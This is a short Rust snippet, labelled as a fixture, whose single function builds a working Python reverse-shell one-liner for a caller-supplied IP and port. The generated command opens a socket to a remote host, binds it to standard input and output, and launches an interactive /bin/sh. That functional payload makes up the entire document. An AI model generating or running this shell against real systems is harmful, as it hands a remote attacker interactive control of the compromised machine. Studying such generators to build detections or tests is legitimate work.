// Fixture: a Rust payload generator holding a Python socket reverse shell as
// an escaped string. The test address is a documentation range (TEST-NET-3).
pub fn python_shell(ip: &str, port: u16) -> String {
    format!(
        "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{}\",{}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
        ip, port
    )
}
